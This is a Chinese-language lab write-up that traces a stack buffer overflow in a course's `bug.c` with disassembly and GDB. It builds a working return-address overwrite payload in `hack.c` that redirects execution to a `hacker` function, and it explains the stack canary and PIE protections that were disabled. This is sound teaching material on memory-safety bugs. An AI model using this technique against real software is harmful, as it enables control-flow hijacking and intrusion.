# 2.2 能正常回显，就说明复制安全吗？

[实验三第 2.2 题](../实验三.pdf)要求编译 `bug.c` 和 `hack.c`，对程序反汇编，用 GDB 跟踪栈帧，并修改 `code`，使 `outputs` 返回后进入 `hacker`。

下面的命令、反汇编和寄存器数值来自 2026-12-26 在 SSH 服务器上对这份工作区的复核，编译器为 GCC 13.3.0，调试器为 GDB 15.0.50。仓库在题面代码上做过适配：`outputs` 的形参写成 `const char *input`，用 `puts(buffer)` 打印，并在 `main` 中检查参数个数；`hacker` 打印后调用 `exit(0)`。这些改动保留了 `strcpy` 的复制过程。`hack.c` 已经填入这次构建的 `hacker` 地址，不再是题面中的占位字节。

## 15 个字符放得下，16 个字符也放得下吗？

在仓库根目录构建并回到可执行文件所在目录：

```sh
cd labs/lab03
make -B build/t02-stack-and-control-flow/bug build/t02-stack-and-control-flow/hack
cd build/t02-stack-and-control-flow
```

执行完上面的命令后，当前目录是 `labs/lab03/build/t02-stack-and-control-flow`；除非另有说明，后面的命令都在这里执行。先用 15 个字符和 16 个字符试验：

```text
$ ./bug ABCDEFGHIJKLMNO
ABCDEFGHIJKLMNO
$ ./bug ABCDEFGHIJKLMNOP; echo "exit=$?"
ABCDEFGHIJKLMNOP
exit=0
```

两行都正常回显了，连 16 个字符的那次也以状态 0 退出。但 `char buffer[16];` 只有 16 字节，`strcpy` 还要在内容后面写入结束标记 `'\0'`。15 个字符加结束标记正好占 16 字节；16 个字符加结束标记要占 17 字节，最后一次写入已经越过数组。

既然越界了，为什么这一回没有报错？`buffer` 后面紧接着还有不属于数组的栈空间；只多写 1 字节，暂时还没碰到决定函数返回位置的槽。**屏幕上的回显只说明 `puts` 读到了以 `'\0'` 结尾的内容，不能证明前面的复制没有越界。**

把输入增长到 32 个 `A`，shell 会把退出状态显示为 139（128 + 11）。这意味着进程被信号 11，也就是段错误 SIGSEGV 终止了，并不是从 `main` 正常返回：

```text
$ ./bug AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA; echo "exit=$?"
exit=139
```

多写的字节到了哪里，需要先找到 `buffer` 在栈帧中的位置。

## `outputs` 收到的是字符串，还是字符串的地址？

正常路径中，`main` 执行 [bug.c](bug.c) 第 24 行：

```c
outputs(argv[1]);
```

`argv[1]` 的类型是 `char *`，它的值是字符串首字符所在的地址。进入 `outputs` 后，形参 `input` 保存这个地址；`strcpy(buffer, input)` 再按地址逐字节读取字符，直到遇到源字符串的 `'\0'`。

反汇编中，`main` 调用 `outputs` 前后的相关指令是：

```asm
8049250: sub    $0xc,%esp
8049253: push   %eax
8049254: call   80491c4 <outputs>
```

`push %eax` 压入的是四字节地址，不是把整串字符压到栈上；前面的 `sub` 用于调整栈顶，不是第三个实参。到 `outputs` 内，`0x8(%ebp)` 保存的也是这个地址。

复制语句对应的指令是：

```asm
80491d9: push   0x8(%ebp)
80491dc: lea    -0x18(%ebp),%eax
80491df: push   %eax
80491e0: call   8049040 <strcpy@plt>
```

`push 0x8(%ebp)` 把源地址作为第二个实参压栈；`lea -0x18(%ebp),%eax` 算出局部数组的起始地址，随后把它作为目标传给 `strcpy`。这里只有源地址、目标地址和函数本身，没有数组容量。`strcpy` 依靠源的 `'\0'` 决定何时停下，它并不知道目标只有 16 字节。

## `buffer` 之后紧接着什么？

`objdump -M att --no-show-raw-insn --disassemble=outputs ./bug` 给出 `outputs` 在入口和出口处的指令：

```asm
080491c4 <outputs>:
 80491c4: push   %ebp
 80491c5: mov    %esp,%ebp
 80491c7: push   %ebx
 80491c8: sub    $0x14,%esp
 ...
 80491f8: mov    -0x4(%ebp),%ebx
 80491fb: leave
 80491fc: ret
```

`push %ebp` 保存调用者的帧指针，`mov %esp,%ebp` 把当前栈帧的基准设为新的 `%ebp`。接着 `push %ebx` 把原来的 `%ebx` 存到 `%ebp-4`；`sub $0x14,%esp` 留出 20 字节，其中从 `%ebp-0x18` 开始的 16 字节就是 `buffer`，剩下 4 字节未被这次源码使用。

函数返回时，`leave` 等价于先把 `%esp` 移到 `%ebp`，再弹出保存的 `%ebp`。此时 `%esp` 指向原栈帧的 `%ebp+4`，随后的 `ret` 从 `%esp` 所指的这个槽取出返回地址。根据这些偏移，这次运行中的栈帧是：

| 相对 `%ebp` 的地址 | 大小 | 内容 |
| --- | ---: | --- |
| `-0x18` 到 `-0x09` | 16 字节 | `buffer` |
| `-0x08` 到 `-0x05` | 4 字节 | 编译器留下的对齐空隙 |
| `-0x04` 到 `-0x01` | 4 字节 | 保存的 `%ebx` |
| `%ebp` 自身 | 4 字节 | 保存的调用者 `%ebp` |
| `%ebp+4` | 4 字节 | 返回地址 |

所以从 `buffer` 开头到返回地址要走 `0x18 + 4 = 0x1c = 28` 字节。`buffer` 是一个自动局部变量：它只在本次 `outputs` 调用中存在，函数返回后这次调用占用的栈空间就失效。栈帧里的保存寄存器和返回地址不是 C 变量，却与数组相邻；越界写入可以先碰到它们。

## GDB 中，多出来的字节真的写到了返回地址吗？

在可执行文件所在目录运行 `gdb -q ./hack`。`hack` 会通过 `execve` 换成 `bug`，因此先用 `catch exec` 停在新程序开始执行的位置，再在 `strcpy` 那一行设断点：

```gdb
set pagination off
catch exec
run
break bug.c:14
continue
```

这一次停在 `strcpy` 执行前。读出数组和帧指针：

```text
(gdb) p/x &buffer
$1 = 0xffffddd0
(gdb) p/x $ebp
$2 = 0xffffdde8
(gdb) p/x (long)$ebp + 4 - (long)&buffer
$3 = 0x1c
```

`0xffffdde8 - 0xffffddd0` 是 24 字节，再加返回地址槽之前的 4 字节，正好是 28。接着比较执行前后三个关键槽：

| 查看位置 | `strcpy` 前 | `strcpy` 后 | 含义 |
| --- | ---: | ---: | --- |
| `x/wx $ebp-4` | `0xf7f93e34` | `0x58585858` | 保存的 `%ebx` 被覆盖 |
| `x/wx $ebp` | `0xffffde08` | `0x58585858` | 保存的 `%ebp` 被覆盖 |
| `x/wx $ebp+4` | `0x08049259` | `0x08049196` | 返回地址被覆盖 |

`0x58585858` 就是四个字符 `X`。再执行 `next` 让 `strcpy` 调用完成，`x/36bx &buffer` 显示前 28 字节是 `0123456789ABCDEFXXXXXXXXXXXX`，接着是 `96 91 04 08`，最后 `00` 位于偏移 32 处。也就是说，结束标记已经写到数组之外，但四个返回地址字节也因此完整地写到了 `%ebp+4`。

这些 `0xffff...` 地址来自一次运行；换一次运行，绝对地址可能不同。上面真正需要保持的是 `buffer` 到返回地址的 28 字节距离。

## `0x08049196` 是哪个地址，怎样放进字符串？

在同一个 `bug` 中查看符号：

```sh
objdump -M att -d ./bug | grep '<hacker>:'
```

输出以 `08049196 <hacker>:` 开头。本次链接使用了 `-no-pie`，所以这个代码地址是固定的；如果重新链接成 PIE，代码段会随加载位置改变，写死的地址就不能照搬。

[hack.c](hack.c) 中与覆盖直接相关的部分是：

```c
char code[] = "0123456789ABCDEFXXXXXXXXXXXX"
              "\x96\x91\x04\x08"
              "\x00";
```

第一行有 16 个字母数字和 12 个 `X`，共 28 字节。它们依次覆盖 `buffer`、4 字节对齐空隙、保存的 `%ebx` 和保存的 `%ebp`。后面的 `\x96\x91\x04\x08` 才是返回地址的四个字节；x86 按小端序存放这个整数，所以它表示 `0x08049196`。末尾的 `\x00` 让 `strcpy` 在写完地址后停止，不然它还会继续读取后面的数据。

`hack` 把 `arg[0]` 设为 `./bug`，把 `arg[1]` 设为 `code`，再调用 `execve`。这样，`bug` 的 `main` 收到的 `argv[1]` 就是上面那个 33 字节的字符数组（28 字节填充、4 字节地址、1 字节结束标记）。因为路径写成了 `./bug`，`./hack` 要从可执行文件所在目录启动。

## 返回时，CPU 为什么去了 `hacker`？

`strcpy` 之后，`outputs` 还会执行 `puts(buffer)`。此时它读出的字符串从 `buffer` 一直延伸到偏移 32 的 `'\0'`，所以第一行除了填充字符，还包含那四个地址字节；这些字节一般显示成乱码，并不是错误输出。随后执行函数出口：

```asm
80491f8: mov    -0x4(%ebp),%ebx
80491fb: leave
80491fc: ret
```

- `mov -0x4(%ebp),%ebx` 把被覆盖的 `0x58585858` 装入 `%ebx`。
- `leave` 弹出被覆盖的 `%ebp`，所以这时 `%ebp` 也是 `0x58585858`。
- `ret` 从 `%esp` 所指的槽（原栈帧的 `%ebp+4`）取出 `0x08049196` 放入指令指针，下一条指令就是 `hacker` 的第一条指令。

在 GDB 中把断点设在 `0x08049196`，可以同时验证这三点：`$eip` 是 `0x08049196`，但 `$ebp` 和 `$ebx` 都还是 `0x58585858`。`hacker` 的序言先压入 `%ebp`，再用 `mov %esp,%ebp` 重新建立一个可用的帧指针，随后调用 `__x86.get_pc_thunk.bx` 重新取得 `%ebx` 所需的地址。它打印 `being hacked` 后调用 `exit(0)`，不再从这个已经被改坏的帧返回，进程以状态 0 结束。

直接运行 `./hack`，并把输出交给 `xxd -g1`，可以看到第一行结尾确实是四个地址字节：

```text
00000000: 30 31 32 33 34 35 36 37 38 39 41 42 43 44 45 46
00000010: 58 58 58 58 58 58 58 58 58 58 58 58 96 91 04 08
00000020: 0a 62 65 69 6e 67 20 68 61 63 6b 65 64 0a
```

`0a` 是第一行结束的换行，后面是 `being hacked\n`。这比只看终端上的两行文字更能说明 `puts(buffer)` 实际打印了什么。

## 哪些保护措施没有拦住这次写入？

本题的 `bug` 是按下面的命令构建的：

```sh
gcc -m32 -O0 -g -std=c11 -Wall -Wextra -Wpedantic \
    -fno-stack-protector -no-pie -Wno-deprecated-declarations \
    -o bug ../../t02-stack-and-control-flow/bug.c
```

其中与这次结果直接相关的选项是：

- `-fno-stack-protector` 关闭栈保护。若在数组与保存的返回地址之间放入栈金丝雀（stack canary），函数返回前会检查它是否被改写，发现不符就终止程序；本例的栈帧没有这个检查。
- `-no-pie` 让 `hacker` 所在的代码地址固定。若换成 PIE，程序的代码段会随加载位置改变，`code` 中写死的 `0x08049196` 就不再适用。
- `-O0` 让数组访问和帧布局更直接，方便跟踪；偏移由编译器、ABI 和选项共同决定，调用约定本身并不保证一定是 28 字节。

本次 `make` 构建没有加 `-z execstack`，`readelf -W -l ./bug | grep GNU_STACK` 显示栈的权限为 `RW`，没有 `E`。这次攻击并没有向栈写入然后执行新的机器指令；它只把返回地址改成了程序本来就有的 `hacker` 地址，所以不需要可执行栈。服务器的 `/proc/sys/kernel/randomize_va_space` 为 2，但填充长度用的是同一栈帧内的相对位置，地址写入也没有使用栈的绝对地址；固定下来的是 `-no-pie` 下的函数地址。

这些结果只适用于这份源码、这个编译器和这些选项。C 只允许在对象范围内写入，越界即属于未定义行为。这次构建给出的是此次观察到的结果，不能据此认为其他输入、其他程序或其他编译选项也会产生同样的控制流。

## 为什么不能拿 `make check` 当作这次验证的结果？

当前 [lab03 的 Makefile](../Makefile) 中，`check` 仍按旧版 `hack` 的接口，从 `labs/lab03` 目录把 `hacker` 的地址作为命令行参数传进去。可是这份 `hack.c` 的 `main(void)` 不读取这个参数，`execve` 使用的路径还是相对于当前目录的 `./bug`。从 `labs/lab03` 运行时找不到那个 `./bug`，`execve` 失败后 `hack` 仍返回 0。因此这个目标会给出“成功”的退出码，却没有进入 `hacker`。

本文的构建和运行使用前面的直接命令，判断是否成功看 `being hacked` 是否输出以及实际退出状态；`make check` 不作为验证依据。
